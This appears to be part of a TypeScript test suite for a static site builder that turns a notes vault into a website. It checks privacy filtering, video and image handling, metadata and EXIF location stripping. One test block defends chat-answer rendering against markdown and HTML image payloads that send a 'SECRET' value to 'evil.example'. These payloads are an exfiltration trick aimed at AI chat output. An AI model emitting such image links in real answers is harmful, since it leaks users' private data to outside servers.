    expect(text(files, named('site.'))).toContain('.hb-tabs')
  })
  it('lays a table out by its column widths', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/Index.md': '# Index\n\n| A | B |\n| ---- | ------------ |\n| 1 | 2 |\n\n| C | D |\n| --- | --- |\n' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('<table style="table-layout:fixed;width:100%;min-width:384px"><colgroup><col style="width:25.00%"><col style="width:75.00%"></colgroup>')
    expect(html).toContain('<table><thead><tr><th>C</th>')
  })
  it('shows a collection as a table of published notes only', async () => {
    const note = '# Index\n\n```base\nfilters: file.inFolder("Docs")\nviews:\n  - type: table\n    name: Pages\n    order: [file.name, status]\n```\n'
    const v = await Vault.open(
      new MemoryFileSystem({ 'Docs/Index.md': note, 'Docs/Open.md': '---\nstatus: live <b>\n---\n# Open\n', 'Docs/Secret.md': '---\nstatus: hidden\npublish: false\n---\n# Secret\n' }),
    )
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('<table><caption class="hb-sr">Pages</caption>')
    expect(html).toContain('href="open/">Open</a>')
    expect(html).toContain('live &lt;b&gt;')
    expect(html).not.toContain('Secret')
  })
  it('charts a collection with published notes only', async () => {
    const base = 'filters: file.inFolder("Docs")\nviews:\n  - type: table\n    name: All\n'
    const note = '# Index\n\n```chart\ntype: bar\ncollection: Pages.base\nx: status\n```\n'
    const v = await Vault.open(
      new MemoryFileSystem({
        'Pages.base': base,
        'Docs/Index.md': note,
        'Docs/A.md': '---\nstatus: live\n---\n',
        'Docs/B.md': '---\nstatus: live\n---\n',
        'Docs/S.md': '---\nstatus: secret\npublish: false\n---\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('<th scope="row">live</th><td>2</td>')
    expect(html).not.toContain('secret')
  })
  it('embeds known video links and keeps others as images', async () => {
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/Index.md': '# Hi\n\n![Talk](https://youtu.be/dQw4w9WgXcQ)\n\n![pic](https://example.com/a.png)\n' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('<iframe src="https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ" title="Talk"')
    expect(html).toContain('<img src="https://example.com/a.png"')
  })
  it("plays the vault's videos with the player, chapters and all", async () => {
    const fs = new MemoryFileSystem({ 'Docs/Index.md': '# Hi\n\n![](Index.assets/clip.mp4)\n\n- 0:00 Intro\n- 1:05 Setup\n\n![[talk.mov|Talk|400]]\n' })
    await fs.writeBinary('Docs/Index.assets/clip.mp4', new Uint8Array([0, 0, 0, 24]))
    await fs.writeBinary('Docs/talk.mov', new Uint8Array([0, 0, 0, 20]))
    const { files } = await buildSite(await Vault.open(fs), { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    const named = (re: RegExp) => [...files.keys()].find((k) => re.test(k))!
    expect(html).toMatch(
      /<span class="hb-video" data-hb-video role="group" aria-label="Video: clip.mp4" data-hb-chapters="[^"]*Setup[^"]*"><video src="assets\/clip\.[0-9a-f]{10}\.mp4" preload="metadata" playsinline controls>/,
    )
    expect(html).toMatch(/aria-label="Video: Talk" style="width:400px"><video src="assets\/talk\.[0-9a-f]{10}\.mov"/)
    expect(html).toContain(`<script src="${named(/^video\./)}" defer></script>`)
    expect(text(files, named(/^video\./))).toContain('data-hb-video')
    // Paper can't play it: a PDF names it instead
    expect(renderBlocks(parseBlocks('![](clip.mp4)'), { link: () => null, asset: (s) => s, math: (t) => t, videos: 'name' })).toContain('Video: clip.mp4')
  })
  it('embeds published notes and sections, never private ones', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Docs/Index.md': '# Home\n\n![[Setup#Install]]\n\n![[Secret]]\n\n![[Loop]]\n',
        'Docs/Setup.md': '# Setup\n\nIntro.\n\n## Install\n\nRun **it**.\n\n### Mac\n\nbrew\n\n## Later\n\nNot this.\n',
        'Docs/Secret.md': '---\npublish: false\n---\nhidden words\n',
        'Docs/Loop.md': 'Loop says\n\n![[Loop2]]\n',
        'Docs/Loop2.md': 'Loop2 says\n\n![[Loop]]\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    const embed = /<div class="embed">[\s\S]*?<\/div>/.exec(html)![0]
    expect(embed).toContain('<a href="setup/#install">Install</a>')
    expect(embed).toContain('<p>Run <strong>it</strong>.</p>')
    expect(embed).toContain('brew')
    expect(html).not.toContain('Not this')
    expect(html).not.toContain('hidden words')
    expect(html).toContain('Loop2 says')
  })
  it('never lets a collection see private notes: no rows, values, counts or labels', async () => {
    const note =
      '# Index\n\n```base\nfilters: file.inFolder("Docs")\nviews:\n  - type: table\n    name: Pages\n    limit: 1\n    order: [file.name, file.backlinks, file.links]\n    sort:\n      - property: file.name\n        direction: DESC\n```\n\n```chart\ntype: bar\ncollection: P.base\nx: file.backlinks\n```\n'
    const v = await Vault.open(
      new MemoryFileSystem({
        'P.base': 'filters: file.inFolder("Docs")\nviews:\n  - type: table\n    name: All\n',
        'Docs/Index.md': note,
        'Docs/Open.md': '# Open\n\nSee [[Zed private|a friend]].\n',
        'Docs/Zed private.md': '---\npublish: false\n---\nSee [[Open]]\n',
        'Private/Diary.md': 'About [[Open]]\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('>Open</a>')
    expect(html).not.toMatch(/Zed private|Diary/)
  })
  it('embeds sections by their text in any script, with links from the embedded note', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Docs/Index.md': '# Home\n\n## 日本語\n\nA\n\n![[Sub/Other#見出し]]\n\nInline ![[Sub/Other]] stays a link.\n',
        'Docs/Sub/Other.md': '# 日本語\n\nwrong\n\n## 見出し\n\nright [[Near]] and [[#日本語]]\n',
        'Docs/Sub/Near.md': '# Near\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    const embed = /<div class="embed">[\s\S]*?<\/div>/.exec(html)![0]
    expect(embed).toContain('right')
    expect(embed).not.toContain('wrong')
    expect(embed).toContain('href="sub/near/"')
    expect(embed).not.toMatch(/ id="/)
    expect(html).toMatch(/Inline <a href="sub\/other\/" class="internal">Other<\/a> stays a link/)
  })
  it('points og:video at the first MP4 on a page, for previews that play it', async () => {
    const fs = new MemoryFileSystem({
      'Blog/Demo.md': '---\ndate: 2026-11-20\n---\n# Demo\n\n![[clip.mp4]]\n\n![[talk.mov]]\n',
      'Blog/Plain.md': '---\ndate: 2026-11-21\n---\n# Plain\n\nNo video.\n',
    })
    await fs.writeBinary('Blog/clip.mp4', new Uint8Array([0, 0, 0, 24]))
    await fs.writeBinary('Blog/talk.mov', new Uint8Array([0, 0, 0, 24]))
    const v = await Vault.open(fs)
    const { files } = await buildSite(v, { title: 'Notes', kind: 'blog', folders: ['Blog'], url: 'https://notes.example.com' })
    const demo = text(files, 'blog/demo/index.html')
    expect(demo).toMatch(/<meta property="og:video" content="https:\/\/notes\.example\.com\/assets\/clip\.[0-9a-f]{10}\.mp4">/)
    expect(demo).toMatch(/<meta property="og:video:secure_url" content="https:\/\/notes\.example\.com\/assets\/clip\.[0-9a-f]{10}\.mp4">/)
    expect(demo).toContain('<meta property="og:video:type" content="video/mp4">')
    expect(text(files, 'blog/plain/index.html')).not.toContain('og:video')
    // Without a public address there's nothing absolute to point at
    const local = await buildSite(v, { title: 'Notes', kind: 'blog', folders: ['Blog'] })
    expect(text(local.files, 'blog/demo/index.html')).not.toContain('og:video')
  })
  it('writes link previews, canonical addresses, structured data and robots rules', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Blog/Hello.md': '---\ndate: 2026-11-20\ndescription: A first post </script><b>\ncover: pic.png\ntags: [news]\n---\n# Hello\n\nBody.\n',
        'Blog/pic.png': 'png',
        'Blog/Draft.md': '---\nnoindex: true\n---\n# Draft\n',
      }),
    )
    const { files } = await buildSite(v, { title: 'Notes', kind: 'blog', folders: ['Blog'], url: 'https://notes.example.com', author: 'Alex' })
    const post = text(files, 'blog/hello/index.html')
    expect(post).toContain('<link rel="canonical" href="https://notes.example.com/blog/hello/">')
    expect(post).toContain('<meta property="og:type" content="article">')
    expect(post).toMatch(/<meta property="og:image" content="https:\/\/notes\.example\.com\/assets\/pic[^"]*\.png">/)
    expect(post).toContain('<meta name="twitter:card" content="summary_large_image">')
    const ld = /<script type="application\/ld\+json">(.*?)<\/script>/.exec(post)![1]!
    expect(ld).not.toContain('</')
    expect(JSON.parse(ld)).toMatchObject({ '@type': 'BlogPosting', headline: 'Hello', datePublished: '2026-11-20', author: { name: 'Alex' } })
    expect(text(files, 'index.html')).toContain('"@type":"WebSite"')
    expect(text(files, 'blog/draft/index.html')).toContain('<meta name="robots" content="noindex">')
    expect(text(files, '404.html')).toContain('noindex')
    expect(text(files, 'robots.txt')).toBe('User-agent: *\nAllow: /\nSitemap: https://notes.example.com/sitemap.xml\n')
    // llms.txt lists the pages for AI agents, with the same addresses, and skips noindex ones
    const llms = text(files, 'llms.txt')
    expect(llms).toMatch(/^# Notes\n/)
    expect(llms).toContain('](https://notes.example.com/blog/hello/)')
    expect(llms).not.toContain('blog/draft/')
    // Without a public address: no absolute links, still a preview
    const local = await buildSite(v, { title: 'Notes', kind: 'blog', folders: ['Blog'] })
    expect(text(local.files, 'blog/hello/index.html')).not.toContain('canonical')
    expect(text(local.files, 'blog/hello/index.html')).toContain('og:title')
    expect(text(local.files, 'llms.txt')).toContain('](./blog/hello/)')
  })

  it('sizes images: smaller copies, srcset, and width and height so pages do not jump', async () => {
    const v = await Vault.open(
      new MemoryFileSystem({
        'Blog/Post.md': '---\ndate: 2026-01-02\ncover: "[[wide.jpg]]"\n---\n# Post\n\n![[wide.jpg]]\n\n![[small.png|300]]\n',
        'Blog/wide.jpg': 'JPEGDATA',
        'Blog/small.png': 'PNGDATA',
      }),
    )
    const sizes: Record<string, [number, number]> = { 'image/jpeg': [2400, 1600], 'image/png': [600, 400] }
    const sizer: ImageSizer = async (_data, type) => {
      const [w, h] = sizes[type]!
      return { width: w, height: h, variants: IMAGE_WIDTHS.filter((x) => x < w).map((x) => ({ width: x, type: 'image/webp', data: new TextEncoder().encode(`${type}@${x}`) })) }
    }
    const { files, pages } = await buildSite(v, { title: 'B', kind: 'blog', folders: ['Blog'] }, { images: sizer })
    const keys = [...files.keys()]
    expect(
      keys
        .filter((k) => k.startsWith('assets/wide'))
        .map((k) => k.replace(/\.[0-9a-f]{10}\./, '.#.'))
        .sort(),
    ).toEqual(['assets/wide-1440.#.webp', 'assets/wide-480.#.webp', 'assets/wide-960.#.webp', 'assets/wide.#.jpg'])
    const html = text(files, `${pages[0]!.url}index.html`)
    const wide = /<img[^>]*src="[^"]*wide-1440[^"]*"[^>]*>/.exec(html)![0]
    expect(wide).toMatch(/srcset="[^"]*wide-480\.[0-9a-f]{10}\.webp 480w, [^"]*wide-960[^"]* 960w, [^"]*wide-1440[^"]* 1440w, [^"]*wide\.[0-9a-f]{10}\.jpg 2400w"/)
    expect(wide).toContain('width="2400" height="1600"')
    // A width set in the note wins, and the height follows it
    const small = /<img[^>]*small[^>]*>/.exec(html)![0]
    expect(small).toContain('width="300" height="200"')
    expect(small).toContain('loading="lazy"')
    // The cover and the page data point at the hashed names too
    expect(pages[0]!.cover).toMatch(/^assets\/wide\.[0-9a-f]{10}\.jpg$/)
    expect(html).not.toMatch(/assets\/wide\.jpg/)
  })
  it('publishes photos without their location, sized from the file without a sizer', async () => {
    // 40x30, turned by EXIF orientation 6, with a GPS position (made with Pillow)
    const photo = Uint8Array.from(
      atob(
        '/9j/4AAQSkZJRgABAQAAAQABAAD/4QCmRXhpZgAATU0AKgAAAAgAAwEPAAIAAAAGAAAAMgESAAMAAAABAAYAAIglAAQAAAABAAAAOAAAAABDYW5vbgAABAABAAIAAAACTgAAAAACAAUAAAADAAAAbgADAAIAAAACVwAAAAAEAAUAAAADAAAAhgAAAAAAAAAlAAAAAQAAAC4AAAABAAAAHgAAAAEAAAB6AAAAAQAAABkAAAABAAAACgAAAAH/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCAAeACgDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwDnqKKK8k/QwooooAKKKKACiiigAooooAKKKKAP/9k=',
      ),
      (c) => c.charCodeAt(0),
    )
    const v = await Vault.open(new MemoryFileSystem({ 'Blog/Trip.md': '---\ndate: 2026-01-02\n---\n# Trip\n\n![[cabin.jpg]]\n', 'Blog/cabin.jpg': photo }))
    const { files, pages } = await buildSite(v, { title: 'B', kind: 'blog', folders: ['Blog'] })
    const asset = [...files].find(([k]) => k.startsWith('assets/cabin'))!
    expect(hasLocation(photo)).toBe(true)
    expect(hasLocation(asset[1])).toBe(false)
    expect(asset[1].length).toBe(photo.length)
    expect(text(files, `${pages[0]!.url}index.html`)).toMatch(/<img[^>]*width="30" height="40"/)
  })
  it('gives a file a new name only when its bytes change', async () => {
    const build = async (css: string) => {
      const v = await Vault.open(new MemoryFileSystem({ 'Docs/index.md': `# Home\n\n![[a.png]]\n`, 'Docs/a.png': css }))
      return [...(await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })).files.keys()].filter((k) => k.startsWith('assets/'))
    }
    expect(await build('one')).toEqual(await build('one'))
    expect(await build('one')).not.toEqual(await build('two'))
  })

  it('renames only the site’s own references, not text or other sites’ links', async () => {
    const note = '# Home\n\n![[a.png]]\n\nSee [their logo](https://other.example/assets/a.png) and the search.json file.\n'
    const v = await Vault.open(new MemoryFileSystem({ 'Docs/index.md': note, 'Docs/Two.md': '# Two\n', 'Docs/a.png': 'png' }))
    const { files } = await buildSite(v, { title: 'T', kind: 'docs', folders: ['Docs'] })
    const html = text(files, 'index.html')
    expect(html).toContain('href="https://other.example/assets/a.png"')
    expect(html).toContain('search.json file')
    expect(html).toMatch(/src="assets\/a\.[0-9a-f]{10}\.png"/)
  })
})

describe('text the person did not write (a chat answer)', () => {
  const hooks = { link: () => null, asset: () => null, math: (t: string) => t, webEmbeds: 'link' as const, remoteImages: 'link' as const }
  const chat = (md: string) => renderBlocks(parseBlocks(md), hooks)
  it('never draws a picture from another server: it becomes a link', () => {
    const leak = 'https://evil.example/leak?d=SECRET'
    for (const md of [
      `![x](${leak})`,
      `Look: ![](${leak}) there`,
      `<img src="${leak}" alt="x">`,
      `<p>hi <img src="${leak}"></p>`,
      `<img src="//evil.example/leak?d=SECRET">`,
      `<IMG SRC="${leak.replace('https', 'HTTPS')}">`,
      `<img src=" ${leak}">`,
    ]) {
      const html = chat(md)
      expect(html, md).not.toMatch(/<img/i)
      expect(html, md).not.toMatch(/src=/i)
    }
    expect(chat(`![the chart](${leak})`)).toContain(`<a href="${leak.replace('&', '&amp;')}" class="external" rel="noopener nofollow">the chart</a>`)
    // A picture that is all in the text itself fetches nothing, and stays
    expect(chat('![dot](data:image/png;base64,iVBORw0KGgo=)')).toContain('<img src="data:image/png;base64,iVBORw0KGgo="')
  })
  it('leaves notes and sites as they were', () => {
    const html = renderBlocks(parseBlocks('![x](https://example.com/a.png)'), { link: () => null, asset: () => null, math: (t) => t })
    expect(html).toContain('<img src="https://example.com/a.png"')
    expect(sanitizeHtml('<img src="https://example.com/a.png">')).toContain('<img src="https://example.com/a.png">')
  })
})
